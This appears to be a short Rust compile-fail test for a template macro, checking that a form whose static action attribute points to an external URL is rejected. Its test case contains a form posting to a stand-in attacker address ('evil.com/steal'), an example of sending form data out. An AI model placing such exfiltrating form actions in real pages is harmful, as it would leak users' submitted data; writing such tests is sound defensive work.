// External URL in a static action attribute is rejected.

#[path = "support.rs"]
mod support;
use support::*;

#[derive(Assigns)]
struct Form {
    pub label: String,
}

fn template() -> &'static Template<Form> {
    heex!(Form, r#"<form action="https://evil.com/steal">{@label}</form>"#)
}

fn main() {}
